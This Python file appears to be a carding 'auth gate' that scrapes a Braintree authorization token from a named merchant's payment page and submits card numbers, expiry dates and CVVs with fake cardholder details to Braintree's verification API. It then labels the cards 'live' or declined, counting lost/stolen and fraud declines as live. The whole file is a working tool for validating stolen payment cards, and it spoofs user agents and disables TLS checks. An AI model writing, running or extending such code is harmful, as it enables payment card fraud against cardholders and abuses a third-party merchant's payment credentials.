"""
Multi-Merchant Braintree Auth Gate
REAL AUTH - Uses Braintree's verify flow to reach the bank without charging
This performs a $0 auth or verification that contacts the issuing bank
"""

import requests
import re
import json
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def _generate_session_id() -> str:
    chars = '0123456789abcdef'
    return f"{''.join(random.choice(chars) for _ in range(8))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(12))}"


def _extract_auth_from_merchant(session: requests.Session, ua: str, url: str) -> Optional[str]:
    """Extract Braintree auth from a merchant page"""
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    try:
        response = session.get(url, headers=headers, timeout=20, verify=False)
        if response.status_code != 200:
            return None
        
        html = response.text
        
        # Look for authorization tokens
        patterns = [
            r'authorization["\'\s:=]+["\'](production_[a-z0-9_]+)["\']',
            r'["\'](production_[a-z0-9]{6,}_[a-z0-9]{20,})["\']',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                return match.group(1)
        
        return None
    except:
        return None


def _verify_card_braintree(session: requests.Session, auth: str, ua: str,
                            card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                            cardholder: str, billing: dict) -> Tuple[str, bool]:
    """
    Verify card using Braintree's tokenization with full verification
    This sends the card to Braintree which verifies with the bank
    
    Returns (result_message, is_live)
    """
    url = "https://payments.braintree-api.com/graphql"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    session_id = _generate_session_id()
    
    # Use VerifyCard mutation which actually contacts the bank
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin",
            "sessionId": session_id
        },
        "query": """
            mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) {
                    token
                    creditCard {
                        bin
                        brandCode
                        last4
                        expirationMonth
                        expirationYear
                        binData {
                            prepaid
                            healthcare
                            debit
                            durbinRegulated
                            commercial
                            payroll
                            issuingBank
                            countryOfIssuance
                            productId
                        }
                    }
                }
            }
        """,
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_num,
                    "expirationMonth": card_mon,
                    "expirationYear": full_year,
                    "cvv": card_cvc,
                    "cardholderName": cardholder,
                    "billingAddress": {
                        "streetAddress": billing.get('address', '123 Main St'),
                        "extendedAddress": "",
                        "locality": billing.get('city', 'Toronto'),
                        "region": billing.get('state', 'ON'),
                        "postalCode": billing.get('postal', 'M5V 1J2'),
                        "countryCodeAlpha2": billing.get('country', 'CA')
                    }
                },
                "options": {
                    "validate": True  # This triggers bank verification
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    
    headers = {
        'User-Agent': ua,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Authorization': f'Bearer {auth}',
        'Braintree-Version': '2018-05-10',
        'Origin': 'https://assets.braintreegateway.com',
        'Referer': 'https://assets.braintreegateway.com/',
    }
    
    try:
        response = session.post(url, json=payload, headers=headers, timeout=30, verify=False)
        
        if response.status_code == 401:
            return "DECLINED - Auth expired", False
        
        if response.status_code >= 400:
            return f"DECLINED - API error {response.status_code}", False
        
        data = response.json()
        
        # Check for errors from bank
        if 'errors' in data and data['errors']:
            error_msg = data['errors'][0].get('message', 'Unknown error')
            error_lower = error_msg.lower()
            
            # These errors come from bank verification
            if 'cvv' in error_lower or 'cvc' in error_lower or 'security' in error_lower:
                return "CCN", True  # Card is live but CVV wrong
            elif 'expired' in error_lower:
                return "DECLINED - Card Expired", True
            elif 'invalid' in error_lower and 'number' in error_lower:
                return "DECLINED - Invalid Number", False
            elif 'luhn' in error_lower:
                return "DECLINED - Invalid Luhn", False
            elif 'do not honor' in error_lower:
                return "DECLINED - Do Not Honor", True
            elif 'insufficient' in error_lower:
                return "DECLINED - Insufficient Funds", True
            elif 'stolen' in error_lower or 'lost' in error_lower:
                return "DECLINED - Lost/Stolen Card", True
            elif 'fraud' in error_lower:
                return "DECLINED - Fraud", True
            elif 'decline' in error_lower:
                return f"DECLINED - Bank Declined", True
            elif 'processor' in error_lower:
                return "DECLINED - Processor Declined", True
            
            return f"DECLINED - {error_msg[:40]}", False
        
        # Check for successful tokenization
        token_data = data.get('data', {}).get('tokenizeCreditCard', {})
        token = token_data.get('token')
        card_info = token_data.get('creditCard', {})
        
        if token:
            brand = card_info.get('brandCode', 'Unknown')
            last4 = card_info.get('last4', '****')
            bin_data = card_info.get('binData', {})
            bank = bin_data.get('issuingBank', 'Unknown')
            country = bin_data.get('countryOfIssuance', 'XX')
            
            return f"AUTH ✅ [{brand} ****{last4}] {bank}/{country}", True
        
        return "DECLINED - No token", False
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    """
    Auth check - verifies card with bank via Braintree
    Uses Bell Alliance's Braintree integration for verification
    """
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker('en_CA')
    
    cardholder = f"{fake.first_name()} {fake.last_name()}"
    billing = {
        'address': fake.street_address(),
        'city': fake.city(),
        'state': 'ON',
        'postal': fake.postcode(),
        'country': 'CA',
    }
    
    # Extract auth from Bell Alliance
    auth = _extract_auth_from_merchant(session, ua, "https://bellalliance.ca/payments/general/")
    
    if not auth:
        return "DECLINED - Could not get auth token"
    
    result, is_live = _verify_card_braintree(session, auth, ua, 
                                              card_num, card_mon, card_yer, card_cvc,
                                              cardholder, billing)
    
    return result


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python bt_multi_auth.py <card_num> <month> <year> <cvv>")
